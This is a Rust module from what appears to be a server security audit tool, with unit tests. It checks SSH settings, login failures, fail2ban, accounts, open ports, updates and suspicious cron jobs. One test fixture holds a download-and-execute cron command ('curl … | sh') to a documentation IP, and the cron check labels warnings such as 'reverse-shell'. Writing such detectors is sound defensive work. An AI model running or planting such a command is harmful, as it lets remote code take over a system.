        settings.permit_empty_passwords.clone(),
    ));

    let protected = ssh.fail2ban.running;
    let logins = &ssh.logins;
    if logins.available {
        let level = match logins.failed_attempts {
            0 => Level::Ok,
            n if n >= MANY_FAILED_LOGINS && !protected && passwords_allowed => Level::Warn,
            _ => Level::Info,
        };
        let items = logins
            .top_sources
            .iter()
            .take(3)
            .map(|source| format!("{} ({})", source.address, source.attempts))
            .collect();
        checks.push(
            Check::new("failed-logins", level, logins.failed_attempts.to_string())
                .with_items(items),
        );
    } else {
        checks.push(Check::new("failed-logins", Level::Unknown, ""));
    }

    let fail2ban = &ssh.fail2ban;
    checks.push(if fail2ban.running {
        Check::new("fail2ban", Level::Ok, fail2ban.currently_banned.to_string())
            .with_items(fail2ban.banned.iter().take(5).cloned().collect())
    } else if fail2ban.installed {
        Check::new("fail2ban", Level::Warn, "stopped")
    } else if passwords_allowed {
        Check::new("fail2ban", Level::Warn, "not-installed")
    } else {
        // Key-only sign-in cannot be guessed; the tool is a nicety then.
        Check::new("fail2ban", Level::Info, "not-installed")
    });
}

fn account_checks(accounts: &Accounts, checks: &mut Vec<Check>) {
    if accounts.accounts.is_empty() {
        return;
    }
    let extra_roots: Vec<String> = accounts
        .accounts
        .iter()
        .filter(|account| account.uid == 0 && account.name != "root")
        .map(|account| account.name.clone())
        .collect();
    checks.push(if extra_roots.is_empty() {
        Check::new("uid0-accounts", Level::Ok, "0")
    } else {
        Check::new(
            "uid0-accounts",
            Level::Critical,
            extra_roots.len().to_string(),
        )
        .with_items(extra_roots)
    });

    let empty: Vec<String> = accounts
        .accounts
        .iter()
        .filter(|account| account.password == "empty")
        .map(|account| account.name.clone())
        .collect();
    checks.push(if !empty.is_empty() {
        Check::new("empty-passwords", Level::Critical, empty.len().to_string()).with_items(empty)
    } else if accounts.passwords_readable {
        Check::new("empty-passwords", Level::Ok, "0")
    } else {
        Check::new("empty-passwords", Level::Unknown, "")
    });
}

fn port_check(listeners: &[ListeningPort]) -> Check {
    let mut reachable = 0usize;
    let mut risky = Vec::new();
    let mut seen = HashSet::new();
    for port in listeners {
        // "blocked" and "restricted" are not open to everybody; no firewall state means the
        // firewall is missing or unreadable, so the bind address is all there is to go by.
        let open =
            port.is_exposed && !matches!(port.firewall.as_deref(), Some("blocked" | "restricted"));
        if !open || !seen.insert((port.protocol.clone(), port.local_port)) {
            continue;
        }
        reachable += 1;
        if let Some((_, service)) = RISKY_PORTS.iter().find(|(p, _)| *p == port.local_port) {
            risky.push(format!(
                "{}/{} {} ({})",
                port.local_port,
                port.protocol.to_lowercase(),
                service,
                if port.process_name.is_empty() {
                    "?"
                } else {
                    &port.process_name
                }
            ));
        }
    }
    let level = match (reachable, risky.is_empty()) {
        (_, false) => Level::Warn,
        (0, true) => Level::Ok,
        (_, true) => Level::Info,
    };
    Check::new("public-ports", level, reachable.to_string()).with_items(risky)
}

fn cron_check(cron: &[CronEntry], user_crontabs_readable: bool) -> Check {
    let flagged: Vec<&CronEntry> = cron.iter().filter(|e| !e.warnings.is_empty()).collect();
    if flagged.is_empty() {
        // Only the system-wide files were seen: say so instead of reporting a clean result.
        return if user_crontabs_readable {
            Check::new("suspicious-cron", Level::Ok, "0")
        } else {
            Check::new("suspicious-cron", Level::Info, "partial")
        };
    }
    let severe = flagged.iter().any(|entry| {
        entry
            .warnings
            .iter()
            .any(|w| w == "download-exec" || w == "reverse-shell")
    });
    let items = flagged
        .iter()
        .take(5)
        .map(|entry| {
            let command: String = entry.command.chars().take(120).collect();
            format!("{}: {}", entry.user, command)
        })
        .collect();
    Check::new(
        "suspicious-cron",
        if severe { Level::Critical } else { Level::Warn },
        flagged.len().to_string(),
    )
    .with_items(items)
}

/// The full list, in a fixed order.
pub fn build_checks(inputs: &CheckInputs) -> Vec<Check> {
    let mut checks = Vec::new();

    let firewall = inputs.firewall;
    checks.push(match (firewall.installed, firewall.active) {
        (false, _) => Check::new("firewall", Level::Warn, "not-installed"),
        (true, Some(false)) => Check::new("firewall", Level::Warn, "inactive"),
        (true, Some(true)) if firewall.default_incoming == "allow" => {
            Check::new("firewall", Level::Warn, "allow-by-default")
        }
        (true, Some(true)) => Check::new("firewall", Level::Ok, "active"),
        (true, None) => Check::new("firewall", Level::Unknown, ""),
    });

    ssh_checks(inputs.ssh, &mut checks);
    checks.push(port_check(inputs.listeners));

    if let Some(updates) = inputs.updates.filter(|u| u.supported) {
        checks.push(Check::new(
            "security-updates",
            if updates.security_count > 0 {
                Level::Warn
            } else {
                Level::Ok
            },
            updates.security_count.to_string(),
        ));
        checks.push(
            Check::new(
                "reboot-required",
                if updates.reboot_required {
                    Level::Warn
                } else {
                    Level::Ok
                },
                if updates.reboot_required { "yes" } else { "no" },
            )
            .with_items(updates.reboot_packages.iter().take(5).cloned().collect()),
        );
    }
    if inputs.auto_updates.supported {
        let auto = inputs.auto_updates;
        checks.push(if auto.enabled {
            Check::new("auto-updates", Level::Ok, "enabled")
        } else if auto.installed {
            Check::new("auto-updates", Level::Warn, "disabled")
        } else {
            Check::new("auto-updates", Level::Warn, "not-installed")
        });
    }

    account_checks(&inputs.ssh.accounts, &mut checks);
    checks.push(cron_check(inputs.cron, inputs.user_crontabs_readable));

    if inputs.services.supported {
        let failed: Vec<String> = inputs
            .services
            .units
            .iter()
            .filter(|unit| unit.active_state == "failed")
            .take(8)
            .map(|unit| unit.name.clone())
            .collect();
        checks.push(
            Check::new(
                "failed-units",
                if failed.is_empty() {
                    Level::Ok
                } else {
                    Level::Warn
                },
                inputs.services.failed_count.to_string(),
            )
            .with_items(failed),
        );
    }

    checks.push(if inputs.bind_is_public {
        Check::new("webui-bind", Level::Warn, "public")
    } else {
        Check::new("webui-bind", Level::Ok, "local")
    });
    checks
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::services::ServiceUnit;

    const SSHD_DUMP: &str = "\
port 22
addressfamily any
listenaddress [::]:22
listenaddress 0.0.0.0:22
usepam yes
logingracetime 120
x11displayoffset 10
maxauthtries 6
maxsessions 10
permitrootlogin without-password
ignorerhosts yes
pubkeyauthentication yes
passwordauthentication yes
kbdinteractiveauthentication no
permitemptypasswords no
x11forwarding yes
";

    #[test]
    fn sshd_dump_is_parsed() {
        let settings = settings_from_dump(SSHD_DUMP).unwrap();
        assert!(settings.installed);
        assert_eq!(settings.source, "sshd");
        assert_eq!(settings.ports, vec![22]);
        assert_eq!(settings.permit_root_login, "prohibit-password");
        assert_eq!(settings.password_authentication, "yes");
        assert_eq!(settings.kbd_interactive_authentication, "no");
        assert_eq!(settings.max_auth_tries, Some(6));
        assert_eq!(settings.x11_forwarding, "yes");
        assert!(settings_from_dump("").is_none());
        assert!(settings_from_dump("sshd: no hostkeys available -- exiting.\n").is_none());
    }

    #[test]
    fn config_files_are_read_with_includes_and_first_value_wins() {
        let root = std::env::temp_dir().join(format!("mydevice-sshd-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        std::fs::create_dir_all(root.join("sshd_config.d")).unwrap();
        std::fs::write(
            root.join("sshd_config"),
            "# main file\nInclude sshd_config.d/*.conf\nInclude missing.conf\n\
             Port 2222\nPort 22\nPermitRootLogin yes\nPasswordAuthentication yes\n\
             X11Forwarding=yes\nMaxAuthTries \"3\"\n\
             Match User backup\n  PasswordAuthentication no\n  PermitEmptyPasswords yes\n",
        )
        .unwrap();
        // Read first, so its values beat the ones in the main file.
        std::fs::write(
            root.join("sshd_config.d/50-cloud-init.conf"),
            "PasswordAuthentication no\n",
        )
        .unwrap();
        std::fs::write(
            root.join("sshd_config.d/60-hardening.conf"),
            "passwordauthentication yes\nPermitRootLogin no\n",
        )
        .unwrap();
        std::fs::write(root.join("sshd_config.d/ignored.txt"), "Port 9999\n").unwrap();

        let settings = settings_from_files(&root.join("sshd_config"), &root);
        assert_eq!(settings.source, "config");
        assert!(!settings.partial);
        assert_eq!(settings.ports, vec![22, 2222]);
        assert_eq!(settings.password_authentication, "no");
        assert_eq!(settings.permit_root_login, "no");
        assert_eq!(
            settings.permit_empty_passwords, "no",
            "Match block is not global"
        );
        assert_eq!(settings.x11_forwarding, "yes");
        assert_eq!(settings.max_auth_tries, Some(3));

        let missing = settings_from_files(&root.join("nope"), &root);
        assert!(missing.installed && missing.source.is_empty());
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn ssh_messages_are_recognized() {
        let failed = |user: &str, address: &str, port| {
            Some(SshEvent::Failed {
                user: user.to_string(),
                address: address.to_string(),
                port,
            })
        };
        assert_eq!(
            parse_ssh_message("Failed password for root from 203.0.113.50 port 4242 ssh2"),
            failed("root", "203.0.113.50", 4242)
        );
        assert_eq!(
            parse_ssh_message(
                "Failed password for invalid user admin from 203.0.113.50 port 4243 ssh2"
            ),
            failed("admin", "203.0.113.50", 4243)
        );
        assert_eq!(
            parse_ssh_message("Invalid user nosuchuser from 127.0.0.1 port 56406"),
            failed("nosuchuser", "127.0.0.1", 56406)
        );
        assert_eq!(
            parse_ssh_message("Invalid user  from 198.51.100.3 port 1000"),
            failed("", "198.51.100.3", 1000)
        );
        assert_eq!(
            parse_ssh_message(
                "Connection closed by invalid user nosuchuser 127.0.0.1 port 56406 [preauth]"
            ),
            failed("nosuchuser", "127.0.0.1", 56406)
        );
        assert_eq!(
            parse_ssh_message(
                "Connection closed by authenticating user root 2001:db8::9 port 56408 [preauth]"
            ),
            failed("root", "2001:db8::9", 56408)
        );
        assert_eq!(
            parse_ssh_message(
                "Disconnected from authenticating user root 203.0.113.50 port 5 [preauth]"
            ),
            failed("root", "203.0.113.50", 5)
        );
        assert_eq!(
            parse_ssh_message("error: maximum authentication attempts exceeded for invalid user pi from 203.0.113.50 port 7 ssh2 [preauth]"),
            failed("pi", "203.0.113.50", 7)
        );
        // A name made to confuse the parser.
        assert_eq!(
            parse_ssh_message("Failed password for invalid user a from 1.1.1.1 port 1 from 203.0.113.50 port 9 ssh2"),
            failed("a from 1.1.1.1 port 1", "203.0.113.50", 9)
        );
        assert_eq!(
            parse_ssh_message("Accepted publickey for deploy from 198.51.100.7 port 50022 ssh2: ED25519 SHA256:abc"),
            Some(SshEvent::Accepted {
                user: "deploy".to_string(),
                address: "198.51.100.7".to_string(),
                method: "publickey".to_string(),
            })
        );
        for other in [
            "Server listening on 0.0.0.0 port 22.",
            "Connection closed by 203.0.113.50 port 4242",
            "Disconnected from user deploy 198.51.100.7 port 50022",
            "pam_unix(sshd:session): session opened for user deploy(uid=1000) by (uid=0)",
            "Failed password for root from not-an-ip port 22 ssh2",
            "Received disconnect from 203.0.113.50 port 4242:11: Bye Bye [preauth]",
        ] {
            assert_eq!(parse_ssh_message(other), None, "{other}");
        }
    }

    #[test]
    fn attempts_are_counted_per_connection() {
        let mut counter = LoginCounter::default();
        let lines = [
            "1797609000.1 web-01 sshd[1]: Invalid user admin from 203.0.113.50 port 4000",
            "1797609001.1 web-01 sshd[1]: Failed password for invalid user admin from 203.0.113.50 port 4000 ssh2",
            "1797609002.1 web-01 sshd[1]: Connection closed by invalid user admin 203.0.113.50 port 4000 [preauth]",
            "1797609003.1 web-01 sshd[2]: Failed password for root from 203.0.113.50 port 4001 ssh2",
            "1797609004.1 web-01 sshd[3]: Failed password for root from 203.0.113.51 port 4001 ssh2",
            "1797609005.1 web-01 sshd-session[4]: Accepted publickey for deploy from 198.51.100.7 port 50022 ssh2: ED25519 SHA256:x",
            "1797609006.1 web-01 sshd[5]: Accepted password for deploy from 198.51.100.7 port 50023 ssh2",
            "1797609007.1 web-01 sshd[6]: Server listening on 0.0.0.0 port 22.",
            "garbage",
        ];
        for line in lines {
            if let Some((timestamp, message)) = parse_journal_line(line) {
                counter.add(timestamp, message);
            }
        }
        let stats = counter.finish("journal", false);
        assert!(stats.available);
        assert_eq!(stats.failed_attempts, 3);
        assert_eq!(stats.failed_sources, 2);
        assert_eq!(stats.top_sources[0].address, "203.0.113.50");
        assert_eq!(stats.top_sources[0].attempts, 2);
        assert_eq!(stats.top_sources[0].last_seen, 1_797_609_003);
        assert_eq!(stats.top_sources[0].users, vec!["admin", "root"]);
        assert_eq!(
            stats.top_users[0],
            UserCount {
                user: "root".to_string(),
                attempts: 2
            }
        );
        assert_eq!(stats.accepted_total, 2);
        assert_eq!(stats.accepted[0].method, "password");
        assert_eq!(stats.accepted[1].user, "deploy");
    }

    #[test]
    fn auth_log_lines_are_read_in_both_time_formats() {
        use chrono::TimeZone;
        let now = chrono::Local
            .with_ymd_and_hms(2026, 12, 18, 16, 0, 0)
            .unwrap();
        let (stamp, message) = parse_auth_log_line(
            "2026-12-18T15:49:34.681877+00:00 web-01 sshd[450]: Invalid user x from 127.0.0.1 port 5",
            now,
        )
        .unwrap();
        assert_eq!(stamp, 1_797_608_974);
        assert_eq!(message, "Invalid user x from 127.0.0.1 port 5");

        let (stamp, message) =
            parse_auth_log_line("Dec 18 15:49:34 web-01 sshd-session[450]: Accepted password for a from 1.2.3.4 port 5 ssh2", now)
                .unwrap();
        let expected = chrono::Local
            .with_ymd_and_hms(2026, 12, 18, 15, 49, 34)
            .unwrap();
        assert_eq!(stamp, expected.timestamp());
        assert!(message.starts_with("Accepted password"));

        // A date that would be in the future belongs to last year.
        let (stamp, _) = parse_auth_log_line(
            "Dec 31 23:00:00 web-01 sshd[1]: Invalid user x from 127.0.0.1 port 5",
            now,
        )
        .unwrap();
        let expected = chrono::Local
            .with_ymd_and_hms(2025, 12, 31, 23, 0, 0)
            .unwrap();
        assert_eq!(stamp, expected.timestamp());

        assert!(parse_auth_log_line(
            "Dec 18 15:49:34 web-01 sudo: pam_unix(sudo:session): opened",
            now
        )
        .is_none());
        assert!(parse_auth_log_line(
            "2026-12-18T15:49:34+00:00 web-01 CRON[9]: (root) CMD (x)",
            now
        )
        .is_none());
        assert!(parse_auth_log_line("short", now).is_none());
    }

    #[test]
    fn who_output_is_parsed() {
        let sessions = parse_who(
            "deploy   pts/0        2026-12-18 15:49 (203.0.113.5)\nroot     tty1         2026-12-18 09:00\nops      pts/1        Dec 18 15:50 (2001:db8::7)\nx        pts/2        2026-12-18 15:51 (tmux(812).%0)\n",
        );
        assert_eq!(sessions.len(), 4);
        assert_eq!(sessions[0].from, "203.0.113.5");
        assert_eq!(sessions[0].since, "2026-12-18 15:49");
        assert_eq!(sessions[1].from, "");
        assert_eq!(sessions[2].since, "Dec 18 15:50");
        let addresses = session_addresses(&sessions);
        assert_eq!(addresses.len(), 2);
        assert!(addresses.contains(&"2001:db8::7".parse().unwrap()));
    }

    #[test]
    fn fail2ban_status_is_parsed() {
        let text = "Status for the jail: sshd\n|- Filter\n|  |- Currently failed: 2\n|  |- Total failed:     31\n|  `- Journal matches:  _SYSTEMD_UNIT=sshd.service + _COMM=sshd\n`- Actions\n   |- Currently banned: 2\n   |- Total banned:     7\n   `- Banned IP list:   203.0.113.50 203.0.113.51\n";
        let (currently, total, banned) = parse_fail2ban(text).unwrap();
        assert_eq!((currently, total), (2, 7));
        assert_eq!(banned, vec!["203.0.113.50", "203.0.113.51"]);
        assert!(parse_fail2ban("ERROR   Failed to access socket path").is_none());
    }

    #[test]
    fn accounts_are_built_from_the_system_files() {
        let passwd = "\
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
sshd:x:102:65534::/run/sshd:/usr/sbin/nologin
deploy:x:1000:1000::/home/deploy:/bin/bash
ops:x:1001:1001::/home/ops:/bin/zsh
toor:x:0:0::/root:/bin/sh
guest:x:1002:1002::/home/guest:/bin/bash
svc:x:999:999::/var/lib/svc:/usr/sbin/nologin
";
        let shadow = "\
root:*:20000:0:99999:7:::
daemon:*:20000:0:99999:7:::
sshd:!:20000::::::
deploy:$y$j9T$abc$def:20000:0:99999:7:::
ops:!$y$j9T$abc$def:20000:0:99999:7:::
toor:$6$abc$def:20000:0:99999:7:::
guest::20000:0:99999:7:::
svc::20000:0:99999:7:::
";
        let group = "root:x:0:\nsudo:x:27:deploy,ops\nusers:x:100:guest\n";
        let accounts = build_accounts(passwd, Some(shadow), group, |home| {
            if home == Path::new("/home/deploy") {
                parse_authorized_keys(
                    "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIAbCdEfGhIjKlMnOp deploy@laptop\n",
                )
            } else {
                Vec::new()
            }
        });
        assert!(accounts.passwords_readable);
        let names: Vec<&str> = accounts.accounts.iter().map(|a| a.name.as_str()).collect();
        assert_eq!(names, vec!["root", "toor", "svc", "deploy", "ops", "guest"]);
        let by_name = |name: &str| accounts.accounts.iter().find(|a| a.name == name).unwrap();
        assert_eq!(by_name("root").password, "locked");
        assert!(by_name("root").sudo);
        assert_eq!(by_name("deploy").password, "set");
        assert!(by_name("deploy").sudo);
        assert_eq!(by_name("deploy").keys.len(), 1);
        assert_eq!(by_name("ops").password, "locked");
        assert_eq!(by_name("guest").password, "empty");
        assert!(!by_name("guest").sudo);
        assert_eq!(
            by_name("svc").password,
            "empty",
            "listed despite the nologin shell"
        );

        let unreadable = build_accounts(passwd, None, group, |_| Vec::new());
        assert!(!unreadable.passwords_readable);
        assert!(unreadable.accounts.iter().all(|a| a.password == "unknown"));
        assert_eq!(unreadable.accounts.len(), 5);
    }

    #[test]
    fn authorized_keys_are_parsed() {
        let keys = parse_authorized_keys(
            "# laptop\nssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIAbCdEfGhIjKlMnOpQrStUv deploy@laptop\n\
             command=\"/usr/bin/rrsync /srv\",no-pty,from=\"10.0.0.0/8\" ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAAB backup job\n\
             ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTY=\n\
             not a key line\n\n",
        );
        assert_eq!(keys.len(), 3);
        assert_eq!(keys[0].kind, "ssh-ed25519");
        assert_eq!(keys[0].comment, "deploy@laptop");
        assert_eq!(keys[0].tail, "MnOpQrStUv");
        assert!(!keys[0].restricted);
        assert!(keys[1].restricted);
        assert_eq!(keys[1].kind, "ssh-rsa");
        assert_eq!(keys[1].comment, "backup job");
        assert_eq!(keys[2].comment, "");
    }

    #[test]
    fn periodic_settings_decide_automatic_updates() {
        let on = "APT::Periodic \"\";\nAPT::Periodic::Update-Package-Lists \"1\";\nAPT::Periodic::Unattended-Upgrade \"1\";\n";
        assert!(periodic_enabled(on));
        assert!(!periodic_enabled(&on.replace(
            "Unattended-Upgrade \"1\"",
            "Unattended-Upgrade \"0\""
        )));
        assert!(!periodic_enabled(
            "APT::Periodic::Update-Package-Lists \"1\";\n"
        ));
        assert!(!periodic_enabled(""));
    }

    fn listener(port: u16, process: &str, exposed: bool, firewall: Option<&str>) -> ListeningPort {
        ListeningPort {
            protocol: "TCP".to_string(),
            local_address: if exposed { "0.0.0.0" } else { "127.0.0.1" }.to_string(),
            local_port: port,
            state: "LISTEN".to_string(),
            pid: 10,
            process_name: process.to_string(),
            is_exposed: exposed,
            is_protected: false,
            firewall: firewall.map(str::to_string),
        }
    }

    fn overview(settings: SshSettings) -> SshOverview {
        SshOverview {
            settings,
            sessions: Vec::new(),
            logins: LoginStats {
                available: true,
                ..LoginStats::default()
            },
            fail2ban: Fail2banStatus::default(),
            accounts: Accounts::default(),
            is_root: true,
        }
    }

    fn level_of(checks: &[Check], id: &str) -> Level {
        checks
            .iter()
            .find(|check| check.id == id)
            .unwrap_or_else(|| panic!("no check {id}"))
            .level
    }

    #[test]
    fn a_hardened_server_passes() {
        let mut settings = settings_from_dump(SSHD_DUMP).unwrap();
        settings.password_authentication = "no".to_string();
        let mut ssh = overview(settings);
        ssh.fail2ban = Fail2banStatus {
            installed: true,
            running: true,
            jail_active: true,
            ..Fail2banStatus::default()
        };
        ssh.accounts = build_accounts(
            "root:x:0:0::/root:/bin/bash\ndeploy:x:1000:1000::/home/deploy:/bin/bash\n",
            Some("root:*:1::::::\ndeploy:$y$x:1::::::\n"),
            "",
            |_| Vec::new(),
        );
        let firewall = FirewallStatus {
            installed: true,
            readable: true,
            active: Some(true),
            default_incoming: "deny".to_string(),
            ..FirewallStatus::default()
        };
        let listeners = [
            listener(22, "sshd", true, Some("limited")),
            listener(443, "nginx", true, Some("open")),
            listener(5432, "postgres", false, None),
            listener(6379, "redis-server", true, Some("blocked")),
        ];
        let services = ServicesOverview {
            supported: true,
            ..ServicesOverview::default()
        };
        let updates = UpdatesOverview {
            supported: true,
            ..UpdatesOverview::default()
        };
        let checks = build_checks(&CheckInputs {
            firewall: &firewall,
            ssh: &ssh,
            auto_updates: AutoUpdates {
                supported: true,
                installed: true,
                enabled: true,
            },
            listeners: &listeners,
            cron: &[],
            user_crontabs_readable: true,
            services: &services,
            updates: Some(&updates),
            bind_is_public: false,
        });
        for check in &checks {
            assert!(
                matches!(check.level, Level::Ok | Level::Info),
                "{} is {:?}",
                check.id,
                check.level
            );
        }
        let ports = checks.iter().find(|c| c.id == "public-ports").unwrap();
        assert_eq!((ports.level, ports.value.as_str()), (Level::Info, "2"));
        assert_eq!(checks.len(), 15);
    }

    #[test]
    fn a_careless_server_is_flagged() {
        let mut settings = settings_from_dump(SSHD_DUMP).unwrap();
        settings.permit_root_login = "yes".to_string();
        settings.permit_empty_passwords = "yes".to_string();
        let mut ssh = overview(settings);
        ssh.logins.failed_attempts = 4200;
        ssh.logins.top_sources = vec![SourceCount {
            address: "203.0.113.50".to_string(),
            attempts: 3000,
            last_seen: 1,
            users: vec!["root".to_string()],
        }];
        ssh.accounts = build_accounts(
            "root:x:0:0::/root:/bin/bash\ntoor:x:0:0::/root:/bin/sh\nguest:x:1002:1002::/home/guest:/bin/bash\n",
            Some("root:$y$x:1::::::\ntoor:$y$x:1::::::\nguest::1::::::\n"),
            "",
            |_| Vec::new(),
        );
        let firewall = FirewallStatus {
            installed: true,
            active: Some(false),
            ..FirewallStatus::default()
        };
        let listeners = [
            listener(22, "sshd", true, Some("inactive")),
            listener(3306, "mysqld", true, Some("inactive")),
            listener(6379, "docker-proxy", true, Some("inactive")),
        ];
        let cron = [
            CronEntry {
                source: "/var/spool/cron/crontabs/www-data".to_string(),
                line: 1,
                schedule: "* * * * *".to_string(),
                user: "www-data".to_string(),
                command: "curl -s http://203.0.113.7/x | sh".to_string(),
                warnings: vec!["download-exec".to_string()],
            },
            CronEntry {
                source: "/etc/crontab".to_string(),
                line: 2,
                schedule: "@daily".to_string(),
                user: "root".to_string(),
                command: "/usr/bin/certbot renew".to_string(),
                warnings: Vec::new(),
            },
        ];
        let failed_unit = ServiceUnit {
            name: "app.service".to_string(),
            description: String::new(),
            load_state: "loaded".to_string(),
            active_state: "failed".to_string(),
            sub_state: "failed".to_string(),
            file_state: "enabled".to_string(),
            is_protected: false,
        };
        let services = ServicesOverview {
            supported: true,
            failed_count: 1,
            units: vec![failed_unit],
            ..ServicesOverview::default()
        };
        let updates = UpdatesOverview {
            supported: true,
            security_count: 4,
            reboot_required: true,
            ..UpdatesOverview::default()
        };
        let checks = build_checks(&CheckInputs {
            firewall: &firewall,
            ssh: &ssh,
            auto_updates: AutoUpdates {
                supported: true,
                installed: false,
                enabled: false,
            },
            listeners: &listeners,
            cron: &cron,
            user_crontabs_readable: true,
            services: &services,
            updates: Some(&updates),
            bind_is_public: true,
        });
        assert_eq!(level_of(&checks, "firewall"), Level::Warn);
        assert_eq!(level_of(&checks, "ssh-root-login"), Level::Critical);
        assert_eq!(level_of(&checks, "ssh-password-auth"), Level::Warn);
        assert_eq!(level_of(&checks, "ssh-empty-passwords"), Level::Critical);
        assert_eq!(level_of(&checks, "failed-logins"), Level::Warn);
        assert_eq!(level_of(&checks, "fail2ban"), Level::Warn);
        assert_eq!(level_of(&checks, "public-ports"), Level::Warn);
        assert_eq!(level_of(&checks, "security-updates"), Level::Warn);
        assert_eq!(level_of(&checks, "reboot-required"), Level::Warn);
        assert_eq!(level_of(&checks, "auto-updates"), Level::Warn);
        assert_eq!(level_of(&checks, "uid0-accounts"), Level::Critical);
        assert_eq!(level_of(&checks, "empty-passwords"), Level::Critical);
        assert_eq!(level_of(&checks, "suspicious-cron"), Level::Critical);
        assert_eq!(level_of(&checks, "failed-units"), Level::Warn);
        assert_eq!(level_of(&checks, "webui-bind"), Level::Warn);

        let ports = checks.iter().find(|c| c.id == "public-ports").unwrap();
        assert_eq!(ports.value, "3");
        assert_eq!(
            ports.items,
            vec!["3306/tcp MySQL (mysqld)", "6379/tcp Redis (docker-proxy)"]
        );
        let cron = checks.iter().find(|c| c.id == "suspicious-cron").unwrap();
        assert_eq!(
            cron.items,
            vec!["www-data: curl -s http://203.0.113.7/x | sh"]
        );
        let logins = checks.iter().find(|c| c.id == "failed-logins").unwrap();
        assert_eq!(logins.items, vec!["203.0.113.50 (3000)"]);
    }

    #[test]
    fn what_cannot_be_read_is_unknown_not_fine() {
        let mut settings = settings_from_dump(SSHD_DUMP).unwrap();
        settings.source = "config".to_string();
        settings.partial = true;
        let mut ssh = overview(settings);
        ssh.logins.available = false;
        ssh.is_root = false;
        ssh.accounts = build_accounts("root:x:0:0::/root:/bin/bash\n", None, "", |_| Vec::new());
        let firewall = FirewallStatus {
            installed: true,
            ..FirewallStatus::default()
        };
        let checks = build_checks(&CheckInputs {
            firewall: &firewall,
            ssh: &ssh,
            auto_updates: AutoUpdates::default(),
            listeners: &[],
            cron: &[],
            user_crontabs_readable: false,
            services: &ServicesOverview::default(),
            updates: None,
            bind_is_public: false,
        });
        for id in [
            "firewall",
            "ssh-root-login",
            "ssh-password-auth",
            "failed-logins",
            "empty-passwords",
        ] {
            assert_eq!(level_of(&checks, id), Level::Unknown, "{id}");
        }
        // Only the system-wide cron files were seen: a note, not a pass.
        let cron = checks.iter().find(|c| c.id == "suspicious-cron").unwrap();
        assert_eq!((cron.level, cron.value.as_str()), (Level::Info, "partial"));
        assert!(checks
            .iter()
            .all(|c| c.id != "auto-updates" && c.id != "failed-units"));

        // No SSH server at all: no SSH findings.
        let none = overview(SshSettings::default());
        let checks = build_checks(&CheckInputs {
            firewall: &FirewallStatus::default(),
            ssh: &none,
            auto_updates: AutoUpdates::default(),
            listeners: &[],
            cron: &[],
            user_crontabs_readable: true,
            services: &ServicesOverview::default(),
            updates: None,
            bind_is_public: false,
        });
        assert!(checks
            .iter()
            .all(|c| !c.id.starts_with("ssh-") && c.id != "fail2ban"));
        assert_eq!(level_of(&checks, "firewall"), Level::Warn);
    }
}
